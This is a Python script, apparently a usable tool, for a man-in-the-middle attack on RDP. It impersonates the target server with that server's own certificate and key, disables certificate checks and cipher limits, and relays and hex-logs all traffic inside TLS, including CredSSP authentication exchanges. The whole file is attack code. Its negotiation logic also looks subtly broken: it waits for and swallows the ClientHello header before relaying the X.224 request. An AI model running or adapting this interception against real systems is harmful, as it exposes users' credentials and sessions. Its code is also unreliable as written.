#!/usr/bin/env python3
"""RDP TLS man-in-the-middle proxy.

Terminates the client-side TLS session with the *target server's own*
certificate (so the CredSSP public-key binding still matches) and opens a
separate TLS session towards the real RDP server.  Everything inside TLS
(CredSSP TSRequest/TSResponse, MCS PDUs) is relayed verbatim and logged as hex.

Usage:
  python mitm.py --listen 127.0.0.1:3390 --target 192.0.2.10:3389 \
                 --cert rdp810-cert.pem --key rdp810-key.pem --log mitm.log
"""
import argparse
import os
import socket
import ssl
import sys
import threading
import time

TS = b"\x16\x03\x01"  # TLS 1.x ClientHello record header (also 16 03 03)


class Log:
    def __init__(self, path):
        self.lock = threading.Lock()
        self.f = open(path, "ab", buffering=0)
        self.t0 = time.time()

    def write(self, tag, data):
        with self.lock:
            self.f.write(
                ("\n[%8.3f] %s len=%d\n%s\n"
                 % (time.time() - self.t0, tag, len(data), data.hex())).encode())

    def note(self, msg):
        with self.lock:
            self.f.write(("\n[%8.3f] %s\n" % (time.time() - self.t0, msg)).encode())


def recv_until_hello(sock, log):
    """Relay the clear-text X.224 negotiation and stop right before the
    client's TLS ClientHello.  Returns the bytes already forwarded."""
    buf = b""
    while True:
        b = sock.recv(1)
        if not b:
            raise OSError("client closed during negotiation")
        buf += b
        if len(buf) >= 3 and buf[-3:] == TS:
            # back off the ClientHello record header; it will be replayed by TLS
            buf = buf[:-3]
            log.write("CLIENT-PREAMBLE", buf)
            return buf


def tls_server(conn, certfile, keyfile, log):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(certfile, keyfile)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers("ALL:@SECLEVEL=0")
    except ssl.SSLError:
        pass
    s = ctx.wrap_socket(conn, server_side=True)
    log.note("client-side TLS established: %s %s" % (s.version(), s.cipher()))
    return s


def tls_client(host, port, log, sni):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers("ALL:@SECLEVEL=0")
    except ssl.SSLError:
        pass
    raw = socket.create_connection((host, port), timeout=20)
    s = ctx.wrap_socket(raw, server_hostname=sni or host)
    log.note("server-side TLS established: %s %s" % (s.version(), s.cipher()))
    return s


def pump(src, dst, tag, log):
    try:
        while True:
            data = src.recv(65536)
            if not data:
                break
            log.write(tag, data)
            dst.sendall(data)
    except Exception as exc:  # noqa: BLE001
        log.note("%s stopped: %r" % (tag, exc))
    try:
        dst.shutdown(socket.SHUT_WR)
    except OSError:
        pass


def handle(client, args, log):
    up = socket.create_connection((args.target_host, args.target_port), timeout=20)
    # 1. clear-text X.224 negotiation, relayed verbatim
    preamble = recv_until_hello(client, log)
    up.sendall(preamble)
    cc = up.recv(4096)
    log.write("SERVER-X224-CC", cc)
    client.sendall(cc)
    # 2. two independent TLS sessions
    s_up = tls_client(args.target_host, args.target_port, log, args.sni)
    s_down = tls_server(client, args.cert, args.key, log)
    # 3. relay plaintext
    t1 = threading.Thread(target=pump, args=(s_down, s_up, "C->S", log), daemon=True)
    t2 = threading.Thread(target=pump, args=(s_up, s_down, "S->C", log), daemon=True)
    t1.start()
    t2.start()
    t1.join()
    t2.join()
    log.note("connection closed")
    try:
        s_up.close()
    except OSError:
        pass
    try:
        s_down.close()
    except OSError:
        pass
    up.close()
    client.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen", default="127.0.0.1:3390")
    ap.add_argument("--target", default="192.0.2.10:3389")
    ap.add_argument("--cert", required=True)
    ap.add_argument("--key", required=True)
    ap.add_argument("--log", required=True)
    ap.add_argument("--sni", default="")
    args = ap.parse_args()
    args.target_host, args.target_port = args.target.split(":")
    args.target_port = int(args.target_port)
    lhost, lport = args.listen.split(":")
    lport = int(lport)

    log = Log(args.log)
    log.note("MITM start listen=%s target=%s" % (args.listen, args.target))
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((lhost, lport))
    srv.listen(5)
    while True:
        conn, addr = srv.accept()
        log.note("client connected from %s" % (addr,))
        threading.Thread(target=handle, args=(conn, args, log), daemon=True).start()


if __name__ == "__main__":
    main()
